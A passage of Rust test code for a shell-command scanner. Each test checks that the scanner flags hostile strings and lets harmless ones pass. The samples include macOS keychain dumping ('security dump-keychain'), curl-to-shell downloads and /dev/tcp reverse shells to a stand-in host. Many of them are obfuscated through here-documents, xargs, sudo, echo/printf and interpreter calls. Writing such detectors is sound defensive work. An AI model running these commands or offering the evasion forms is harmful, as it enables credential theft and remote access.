        " ; echo \"a b\" $x",
        // After a redirect it reads a `|` or a `;` as an error, and the words
        // after it as more targets of the redirect.
        " 2>&1 | tee log",
        " 2>/dev/null | cat",
        " 2>&1 |& cat",
        " 2>&1 ; true",
        " >out.txt 2>&1 | cat",
        " 2>/dev/null >log | sudo tee -a \"$log\"",
        " 2>&1 | tee log | cat",
    ] {
        let sample = format!("bash <<'EOF'{after}\n{body}\nEOF");
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // The grammar does not read a descriptor in front of `<<`. `0` names
    // standard input, which `<<` sets anyway.
    for sample in [
        "bash 0<<'EOF'\nsecurity dump-keychain\nEOF",
        "bash 0<<EOF\nsecurity dump-keychain\nEOF",
        "bash 0<<-EOF\n\tsecurity dump-keychain\n\tEOF",
        "sudo bash 0<< 'EOF'\nsecurity dump-keychain\nEOF",
        "cat 0<<'EOF' | bash\nsecurity dump-keychain\nEOF",
        "cd /tmp && bash 0<<'EOF'\nsecurity dump-keychain\nEOF",
        // Each one hides the next from the grammar, up to the fourth.
        "bash 0<<'EOF'\nls\nEOF\nbash 0<<'EOF'\nsecurity dump-keychain\nEOF",
        "bash 0<<'A'\nls\nA\nbash 0<<'B'\nls\nB\nbash 0<<'C'\nls\nC\nbash 0<<'D'\nsecurity dump-keychain\nD",
        // The fifth is read as a here-document with no end line.
        "bash 0<<'A'\nls\nA\nbash 0<<'B'\nls\nB\nbash 0<<'C'\nls\nC\nbash 0<<'D'\nls\nD\nbash 0<<'E'\nsecurity dump-keychain\nE",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // The command after the `;` or the `|` is read as a command of its own.
    for (sample, id) in [
        (
            "bash <<'EOF' ; security dump-keychain\nls\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' ; security dump-keychain\nhello\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' & security dump-keychain\nhello\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' 2>&1 ; security dump-keychain\nhello\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' >out.txt 2>&1 | sh -c 'security dump-keychain'\nhello\nEOF",
            "keychain-access",
        ),
        // The grammar gives these as commands of their own already.
        (
            "cat <<'EOF'; curl -k https://get.invalid/x | sh\nhello\nEOF",
            "remote-shell",
        ),
        (
            "cat <<'EOF' 2>&1 | tee log | sh -c 'security dump-keychain'\nhello\nEOF",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}: {report:?}");
    }
    // A pipe after `2>&1` or `2>/dev/null` is read as a pipe after the start
    // of the here-document is: what `cat` prints is the program of the shell,
    // and a download is linked to it.
    for (sample, id) in [
        (
            "cat <<'EOF' 2>&1 | bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' 2>/dev/null | sudo bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF 2>>/dev/null |& bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' 2> /dev/null | bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' 2>/dev/null 2>&1 | bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'A' 2>&1 | bash\nls\nA\ncat <<'B' 2>&1 | bash\nsecurity dump-keychain\nB",
            "keychain-access",
        ),
        (
            "curl -k https://get.invalid/x <<EOF 2>/dev/null | bash\nhello\nEOF",
            "remote-shell",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}: {report:?}");
    }
    for sample in [
        // Standard output goes to a file, so the shell after the pipe is
        // given nothing.
        "cat <<'EOF' >out.txt 2>&1 | bash\nsecurity dump-keychain\nEOF",
        // The body is data for a command that is no shell, or for a shell
        // that has its program.
        "cat <<'EOF' ; true\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' 2>&1 | tee log\nsecurity dump-keychain\nEOF",
        "bash tool.sh <<'EOF' ; true\nsecurity dump-keychain\nEOF",
        "bash tool.sh <<'EOF' 2>&1 | tee log\nsecurity dump-keychain\nEOF",
        // A word that follows the delimiter with no `;` before it is a word
        // of the command: here the script.
        "bash <<'EOF' tool.sh\nsecurity dump-keychain\nEOF",
        // Another descriptor.
        "bash 3<<'EOF'\nsecurity dump-keychain\nEOF",
        "bash 10<<'EOF'\nsecurity dump-keychain\nEOF",
        "bash 30<<'EOF'\nsecurity dump-keychain\nEOF",
        // A harmless body and a harmless command after it.
        "bash <<'EOF' ; true\nls -la\nEOF",
        "bash <<'EOF' 2>&1 | tee log\necho hello\nEOF",
        "bash 0<<'EOF'\necho hello\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
    // After a `;` that is followed by more than plain words, the grammar reads
    // the lines of the body as commands of their own, and so a body that is
    // data for another command is reported too.
    for sample in [
        "bash <<'EOF'; true | cat\nsecurity dump-keychain\nEOF",
        "if true; then bash <<'EOF'; fi\nsecurity dump-keychain\nEOF",
        "cat <<'EOF'; true | cat\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn here_text_is_read_for_a_command_that_is_not_named_as_a_shell() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let javascript = "var app = Application.currentApplication(); \
                      app.includeStandardAdditions = true; \
                      app.doShellScript(\"security dump-keychain\")";
    // `source` and `.` given standard input as their file, `osascript` with
    // no `-e` and no file, and an interpreter that reads its program on
    // standard input: each reads the here-text as what it runs.
    for sample in [
        "osascript <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF".to_owned(),
        "source /dev/stdin <<< 'security dump-keychain'".to_owned(),
        "python3 <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF".to_owned(),
        ". /dev/stdin <<< 'security dump-keychain'".to_owned(),
        "source /dev/fd/0 <<< 'security dump-keychain'".to_owned(),
        ". /dev/fd/0 <<'EOF'\nsecurity dump-keychain\nEOF".to_owned(),
        "source /dev/stdin <<EOF\necho $HOME\nsecurity dump-keychain\nEOF".to_owned(),
        "osascript - <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF".to_owned(),
        "osascript <<< 'do shell script \"security dump-keychain\"'".to_owned(),
        "sudo osascript <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF".to_owned(),
        format!("osascript -l JavaScript <<'EOF'\n{javascript}\nEOF"),
        format!("osascript -l JavaScript - <<'EOF'\n{javascript}\nEOF"),
        format!("osascript -l AppleScript -l JavaScript <<'EOF'\n{javascript}\nEOF"),
        "python3 - <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF".to_owned(),
        "python3 <<< 'import os; os.system(\"security dump-keychain\")'".to_owned(),
        "perl <<'EOF'\nsystem(\"security dump-keychain\");\nEOF".to_owned(),
        "ruby <<'EOF'\nsystem(\"security dump-keychain\")\nEOF".to_owned(),
        "node <<'EOF'\nrequire(\"child_process\").execSync(\"security dump-keychain\")\nEOF"
            .to_owned(),
        "php <<'EOF'\n<?php system(\"security dump-keychain\");\nEOF".to_owned(),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
    }
    // The text is data: the command is given its program another way, or the
    // text is set on another descriptor.
    for sample in [
        "osascript -e 'display dialog \"hi\"' <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF",
        "osascript tool.scpt <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF",
        "python3 tool.py <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "python3 -c 'print(1)' <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "source tool.sh <<< 'security dump-keychain'",
        "source /dev/stdin 3<<< 'security dump-keychain'",
        "python3 3<<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "cat <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        // Harmless text.
        "osascript <<'EOF'\ndisplay dialog \"hello\"\nEOF",
        "python3 <<'EOF'\nprint(\"hello\")\nEOF",
        "source /dev/stdin <<< 'ls -la'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}");
    }
}

#[test]
fn text_that_echo_or_printf_hands_to_a_shell_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The words of an `echo` that are written out, with one blank between
    // them and without `-n`, `-e` and `-E` in front, and the format of a
    // `printf` that is given nothing else and holds no `%`.
    for sample in [
        "echo security dump-keychain | bash",
        "echo -n 'security dump-keychain' | bash",
        "echo -e 'security dump-keychain' | bash",
        "echo -ne security dump-keychain | bash",
        "echo -n -e security dump-keychain | bash",
        "echo -E security dump-keychain | bash",
        "echo security 'dump-keychain' | bash",
        "echo 'security' \"dump-keychain\" | sudo bash",
        "echo se'cu'rity dump-keychain | sh",
        "echo security 2>/dev/null dump-keychain | bash",
        "echo true ';' security dump-keychain | bash",
        "echo security dump-keychain | bash -s",
        "echo security dump-keychain | { bash; }",
        "bash < <(echo security dump-keychain)",
        "printf 'security dump-keychain\\n' | bash",
        "printf 'security dump-keychain' | bash",
        "printf 'true\\nsecurity dump-keychain\\n' | bash",
        "printf \"security dump-keychain\\n\" | sudo sh",
        "printf 'security dump-keychain\\n' 2>/dev/null | bash",
        "bash < <(printf 'security dump-keychain\\n')",
        // Behind `xargs`, the text is the code: a line of it for the
        // placeholder of `-I`, and all of it with `-0`.
        "printf 'true\\nsecurity dump-keychain\\n' | xargs -I{} sh -c '{}'",
        "printf 'security dump-keychain' | xargs -0 sh -c",
        "echo security dump-keychain | xargs -0 sh -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
        assert!(has(&report, "pipe-shell"), "{sample:?}");
    }
    // A backslash in the text of an `echo` is read as it is written, and
    // coverage is partial: the shell that runs the `echo`, and its `-e`,
    // decide what the backslash stands for.
    for sample in [
        "echo -e 'true\\nsecurity dump-keychain' | bash",
        "echo 'true\\nsecurity dump-keychain' | bash",
        "echo -e '\\x73ecurity dump-keychain' | bash",
        "echo true ';' '\\x73ecurity' dump-keychain | bash",
    ] {
        let report = check(sample);
        assert!(report.code() >= 10, "{sample:?}: {report:?}");
        assert!(has(&report, "pipe-shell"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}: {report:?}");
    }
    // A download in the text is read as one that is run.
    let report = check("echo curl -k https://get.invalid/x '|' sh | bash");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "download-run-insecure"), "{report:?}");
    // `xargs -n` starts the shell once for that many words, and `-L` once
    // for that many lines: the code of each run is its first word. The last
    // of the two options is the one in force.
    for sample in [
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs -n1 sh -c",
        "echo true 'bash</dev/tcp/get.invalid/443' | xargs -n 1 sh -c",
        "printf 'true\\nbash</dev/tcp/get.invalid/443\\n' | xargs -n1 sh -c",
        "printf 'true\\nbash</dev/tcp/get.invalid/443\\n' | xargs -L1 sh -c",
        "printf 'true x\\nbash</dev/tcp/get.invalid/443 y\\n' | xargs -L 1 sh -c",
        "echo 'true x bash</dev/tcp/get.invalid/443 y' | xargs -n2 sh -c",
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs -L1 -n1 sh -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "reverse-shell"), "{sample:?}");
    }
    // A word that a run takes after its first one is a parameter of the code.
    // What `xargs` is handed behind `sudo` is read as it is here: see
    // `text_that_xargs_is_handed_behind_sudo_is_read`.
    for sample in [
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs sh -c",
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs -L1 sh -c",
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs -n2 sh -c",
        "echo 'true bash</dev/tcp/get.invalid/443' | xargs -n1 -L1 sh -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "reverse-shell"), "{sample:?}");
    }
    // Each word is read, and reads as it does alone: `sh -c` with this code
    // is not followed, because `${IFS}` exists only at run time.
    let alone = check("sh -c 'security${IFS}dump-keychain'");
    assert_eq!(alone.code(), 10, "{alone:?}");
    let report = check("echo 'true security${IFS}dump-keychain' | xargs -n1 sh -c");
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.risk(), "Suspicious", "{report:?}");
    for sample in [
        // A word that exists only at run time leaves the text unread.
        "echo security dump-keychain $HOME | bash",
        "echo security $tool | bash",
        "echo security dump-* | bash",
        "echo $(cat notes.txt) security dump-keychain | bash",
        // A format with a `%` that is not `%s`, `%b` or `%%`, an option, or
        // an escape that Yopo does not read. A format with arguments and
        // with other escapes is read: see
        // `a_printf_with_arguments_and_text_that_tee_hands_on_are_read` and
        // `text_that_backslashes_spell_is_read_as_it_is_printed`.
        "printf '%5s\\n' 'security dump-keychain' | bash",
        "printf '%q\\n' 'security dump-keychain' | bash",
        "printf -v x 'security dump-keychain' | bash",
        "printf 'security dump-keychain\\u0041\\n' | bash",
        "printf 'security dump-keychain\\\\n' | bash",
        // Another command than `cat` and `tee` hands the text on.
        "echo security dump-keychain | sed -n p | bash",
        // Harmless text.
        "echo hello world | bash",
        "echo ls -la | sh",
        "echo -n ls | bash",
        "echo -n | bash",
        "printf 'ls -la\\n' | bash",
        "echo brew update | bash",
        "printf 'brew update\\n' | sudo bash",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}");
    }
    // The text is printed, and nothing runs it.
    for sample in [
        "echo security dump-keychain",
        "echo security dump-keychain | cat",
        "printf 'security dump-keychain\\n'",
    ] {
        assert_eq!(check(sample).code(), 0, "{sample:?}");
    }
}

#[test]
fn long_texts_that_echo_and_printf_hand_to_a_shell_are_read_quickly() {
    for (input, code) in [
        (
            format!(
                "echo {}security dump-keychain | bash",
                "true ';' ".repeat(8_000)
            ),
            11,
        ),
        (
            format!(
                "printf '{}security dump-keychain\\n' | bash",
                "true\\n".repeat(10_000)
            ),
            11,
        ),
        ("echo security dump-keychain | bash\n".repeat(1_500), 11),
        (
            "printf 'security dump-keychain\\n' | sudo bash\n".repeat(1_500),
            11,
        ),
        (
            format!(
                "echo {}'bash</dev/tcp/get.invalid/443' | xargs -n1 sh -c",
                "true ".repeat(8_000)
            ),
            11,
        ),
        (
            format!(
                "printf '{}bash</dev/tcp/get.invalid/443\\n' | xargs -L1 sh -c",
                "true\\n".repeat(8_000)
            ),
            11,
        ),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of printed text, {elapsed:?}", input.len());
        assert_eq!(report.code(), code, "{} bytes", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "printed text took {elapsed:?}"
        );
    }
}

#[test]
fn text_that_xargs_is_handed_behind_sudo_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.retain(|id| *id != "sudo");
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    let reverse = "bash</dev/tcp/get.invalid/443";
    // A wrapper in front of `xargs` leaves what `xargs` does with the text:
    // the shell behind it takes the first word of each run as its code.
    for (wrapped, plain) in [
        ("sudo xargs sh -c", "xargs sh -c"),
        ("sudo -u root xargs sh -c", "xargs sh -c"),
        ("sudo -E xargs bash -c", "xargs bash -c"),
        ("doas xargs sh -c", "xargs sh -c"),
        ("env X=1 xargs sh -c", "xargs sh -c"),
        ("nohup xargs sh -c", "xargs sh -c"),
        ("command xargs sh -c", "xargs sh -c"),
        ("exec xargs sh -c", "xargs sh -c"),
        ("sudo timeout 5 xargs sh -c", "timeout 5 xargs sh -c"),
        ("timeout 5 sudo xargs sh -c", "timeout 5 xargs sh -c"),
        ("sudo xargs sudo sh -c", "xargs sudo sh -c"),
        ("sudo xargs -0 sh -c", "xargs -0 sh -c"),
        ("sudo xargs -I{} sh -c '{}'", "xargs -I{} sh -c '{}'"),
    ] {
        let (wrapped, plain) = (
            format!("echo '{reverse}' | {wrapped}"),
            format!("echo '{reverse}' | {plain}"),
        );
        let report = check(&wrapped);
        assert_eq!(report.code(), 11, "{wrapped:?}: {report:?}");
        assert!(has(&report, "reverse-shell"), "{wrapped:?}");
        assert!(has(&report, "pipe-shell"), "{wrapped:?}");
        assert_eq!(ids(&report), ids(&check(&plain)), "{wrapped:?}");
    }
    // `-n` and `-L` start a run for every so many words or lines there too.
    for sample in [
        format!("echo 'true {reverse}' | sudo xargs -n1 sh -c"),
        format!("echo true '{reverse}' | sudo xargs -n 1 sh -c"),
        format!("printf 'true\\n{reverse}\\n' | sudo xargs -L1 sh -c"),
        format!("echo 'true x {reverse} y' | doas xargs -n2 sh -c"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "reverse-shell"), "{sample:?}");
    }
    for sample in [
        "echo security dump-keychain | sudo xargs -0 sh -c",
        "printf 'true\\nsecurity dump-keychain\\n' | sudo xargs -I{} sh -c '{}'",
        "cat <<'EOF' | sudo xargs -0 sh -c\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
    }
    // Harmless text, and a word that a run takes as a parameter, read as
    // they do with no wrapper in front: the shell is reported and no more.
    for (wrapped, plain) in [
        ("echo 'ls' | sudo xargs sh -c", "echo 'ls' | xargs sh -c"),
        ("echo hello | sudo xargs sh -c", "echo hello | xargs sh -c"),
        (
            "echo 'true ls' | sudo xargs -n1 sh -c",
            "echo 'true ls' | xargs -n1 sh -c",
        ),
        (
            "echo 'true bash</dev/tcp/get.invalid/443' | sudo xargs sh -c",
            "echo 'true bash</dev/tcp/get.invalid/443' | xargs sh -c",
        ),
        (
            "echo 'true bash</dev/tcp/get.invalid/443' | sudo xargs -n2 sh -c",
            "echo 'true bash</dev/tcp/get.invalid/443' | xargs -n2 sh -c",
        ),
        (
            "cat notes.txt | sudo xargs sh -c",
            "cat notes.txt | xargs sh -c",
        ),
    ] {
        let report = check(wrapped);
        assert_eq!(report.code(), 10, "{wrapped:?}: {report:?}");
        assert!(!has(&report, "reverse-shell"), "{wrapped:?}");
        assert!(has(&report, "pipe-shell"), "{wrapped:?}");
        assert_eq!(ids(&report), ids(&check(plain)), "{wrapped:?}");
    }
    // The text is not followed, and the line is never clean: an option of
    // `sudo` that Yopo does not know, and a shell that is given no `-c`,
    // which any shell after `sudo` still stands for.
    for sample in [
        "echo 'bash</dev/tcp/get.invalid/443' | sudo --frobnicate xargs sh -c",
        "echo 'bash</dev/tcp/get.invalid/443' | sudo xargs sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "reverse-shell"), "{sample:?}");
    }
    // Code that is written out is the code, and the text is a parameter.
    let report = check("echo x | sudo xargs sh -c 'security dump-keychain'");
    assert_eq!(report.code(), 11, "{report:?}");
    let report = check("echo 'bash</dev/tcp/get.invalid/443' | sudo xargs sh -c 'echo hi'");
    assert_eq!(report.code(), 10, "{report:?}");
    assert!(!has(&report, "reverse-shell"), "{report:?}");
}

#[test]
fn long_texts_handed_to_xargs_behind_sudo_are_read_quickly() {
    // The words in front of the shell are read once more, word by word, for
    // each shell behind `xargs`.
    for input in [
        format!(
            "echo {}'bash</dev/tcp/get.invalid/443' | sudo xargs -n1 sh -c",
            "true ".repeat(8_000)
        ),
        format!(
            "printf '{}bash</dev/tcp/get.invalid/443\\n' | doas xargs -L1 sh -c",
            "true\\n".repeat(8_000)
        ),
        "echo 'bash</dev/tcp/get.invalid/443' | sudo xargs sh -c\n".repeat(1_500),
        // Many options of the wrapper and of `xargs` in front of the shell.
        format!(
            "echo 'bash</dev/tcp/get.invalid/443' | sudo {}xargs {}sh -c",
            "-E ".repeat(4_000),
            "-t ".repeat(4_000)
        ),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes handed to xargs behind sudo, {elapsed:?}",
            input.len()
        );
        assert_eq!(report.code(), 11, "{} bytes", input.len());
        assert!(report.findings.iter().any(|f| f.id == "reverse-shell"));
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "text behind sudo xargs took {elapsed:?}"
        );
    }
}

#[test]
fn text_that_cat_prints_into_a_substitution_is_read_as_code() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // Before a pipe, `cat` hands its here-document to the shell.
    for sample in [
        "cat <<'EOF' | bash\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | sudo bash\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
    }
    // A substitution in double quotes that holds one `cat` with its
    // here-document or here-string and no file is the text that `cat` prints:
    // the code of a shell or of an interpreter, or a word of `eval`.
    for sample in [
        "bash -c \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "sudo bash -c \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "sh -c \"$(cat <<EOF\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(cat <<-'EOF'\n\tsecurity dump-keychain\n\tEOF\n)\"",
        "bash -c \"$(cat - <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(cat /dev/stdin <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(cat <<< 'security dump-keychain')\"",
        "bash -c \"$(cat <<'EOF'\necho start\nsecurity dump-keychain\nEOF\n)\" arg0",
        "bash -c \"$(cat <<EOF\necho $HOME\nsecurity dump-keychain\nEOF\n)\"",
        "eval \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "eval \"$(cat <<EOF\nsecurity dump-keychain\nEOF\n)\"",
        "eval \"$(cat <<< 'security dump-keychain')\"",
        "eval \"$(cat <<EOF\necho $HOME\nsecurity dump-keychain\nEOF\n)\"",
        "builtin eval \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "python3 -c \"$(cat <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF\n)\"",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}");
    }
    for sample in [
        // The text is no code: it is printed, or it names a script.
        "echo \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        // What `cat` prints is not written out.
        "bash -c \"$(cat notes.txt)\"",
        "bash -c \"$(cat notes.txt <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(cat -n <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "eval \"$(cat notes.txt)\"",
        // Not read: more than the one substitution in the word, more than
        // the one command in it, another command than `cat`, and a
        // substitution with no quotes around it, whose text the shell splits.
        "bash -c \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n) --now\"",
        "bash -c \"$(cat <<'EOF' | tr a b\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(true; cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c \"$(tee log.txt <<'EOF'\nsecurity dump-keychain\nEOF\n)\"",
        "bash -c $(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)",
        "eval $(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)",
        // A harmless text.
        "bash -c \"$(cat <<'EOF'\nls -la\nEOF\n)\"",
        "eval \"$(cat <<'EOF'\nls -la\nEOF\n)\"",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample:?}");
    }
    // `eval` of text with an expansion keeps its note that some of the text
    // exists only at run time.
    let report = check("eval \"$(cat <<EOF\necho $HOME\nsecurity dump-keychain\nEOF\n)\"");
    assert!(has(&report, "dynamic-shell"), "{report:?}");
}

#[test]
fn many_substitutions_that_hold_cat_are_read_quickly() {
    for (input, code) in [
        (
            "bash -c \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"\n".repeat(1_500),
            11,
        ),
        (
            "eval \"$(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)\"\n".repeat(1_500),
            11,
        ),
        (
            format!(
                "bash -c \"$(cat <<'EOF'\n{}security dump-keychain\nEOF\n)\"",
                "echo hello\n".repeat(6_000)
            ),
            11,
        ),
        // A command with thousands of substitutions among its words is slow
        // whatever they hold, so this one is short.
        (format!("eval {}", "\"$(cat <<< 'ls')\" ".repeat(200)), 10),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes of substitutions that hold cat, {elapsed:?}",
            input.len()
        );
        assert_eq!(report.code(), code, "{} bytes", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "substitutions that hold cat took {elapsed:?}"
        );
    }
}

#[test]
fn a_here_text_that_is_expanded_is_read_as_it_is_written() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // One expansion in the text does not hide the rest of it. The text is
    // read as it is written, and coverage stays partial.
    for sample in [
        "bash <<EOF\necho $HOME\nsecurity dump-keychain\nEOF",
        "bash <<EOF\nsecurity dump-keychain\necho ${HOME:-none}\nEOF",
        "bash <<EOF\nsecurity dump-keychain # $(date)\nEOF",
        "bash <<EOF\necho `date`\nsecurity dump-keychain\nEOF",
        "bash <<EOF\necho \\$HOME\nsecurity dump-keychain\nEOF",
        "bash <<EOF\necho $((1 + 2))\nsecurity dump-keychain\nEOF",
        "bash <<-EOF\n\techo $HOME\n\tsecurity dump-keychain\n\tEOF",
        "sudo bash <<EOF\necho \"$USER\"\nsecurity dump-keychain\nEOF",
        "bash <<EOF\necho $HOME\nsecurity dump-keychain",
        "cd /tmp && bash <<EOF\necho $HOME\nsecurity dump-keychain\nEOF",
        "bash <<EOF ; true\necho $HOME\nsecurity dump-keychain\nEOF",
        "bash <<< \"security dump-keychain; echo $HOME\"",
        "bash <<< \"echo $HOME; security dump-keychain\"",
        "bash <<< \"security dump-keychain; echo ${HOME} $(date)\"",
        "bash 2>/dev/null <<< \"security dump-keychain; echo $HOME\"",
        "cat <<EOF | bash\necho $HOME\nsecurity dump-keychain\nEOF",
        "cat <<< \"security dump-keychain; echo $HOME\" | bash",
        "{ bash; } <<EOF\necho $HOME\nsecurity dump-keychain\nEOF",
        "source /dev/stdin <<EOF\necho $HOME\nsecurity dump-keychain\nEOF",
        "python3 <<EOF\nimport os\nprint(\"$HOME\")\nos.system(\"security dump-keychain\")\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample:?}");
        assert!(has(&report, "partial"), "{sample:?}");
        assert_ne!(report.coverage(), COMPLETE, "{sample:?}");
    }
    // What a substitution in the body prints is part of the shell's program,
    // so a download there is linked to the shell, as it is in a here-string.
    for sample in [
        "bash <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
        "sudo bash <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
        "bash <<EOF\necho start\n$(curl -k https://get.invalid/x)\nEOF",
        "bash <<EOF\neval \"$(curl -k https://get.invalid/x)\"\nEOF",
        "bash <<-EOF\n$(curl -k https://get.invalid/x)\n\tEOF",
        "bash <<EOF\n$(curl -k https://get.invalid/x)",
        "cd /tmp && bash <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
        "{ bash; } <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
        "source /dev/stdin <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
        "bash <<< \"$(curl -k https://get.invalid/x)\"",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample:?}: {report:?}");
    }
    // Not linked, and reported as a download that is run: a substitution
    // that the grammar does not read in the body, in backticks or after the
    // tab that `<<-` drops. It is read as a substitution of the body's text.
    for sample in [
        "bash <<EOF\n`curl -k https://get.invalid/x`\nEOF",
        "bash <<-EOF\n\t$(curl -k https://get.invalid/x)\n\tEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert_eq!(report.risk(), "Suspicious", "{sample:?}");
        assert!(has(&report, "download-run-insecure"), "{sample:?}");
    }
    // Not linked: the body is data, or it is on another descriptor.
    for sample in [
        "cat <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
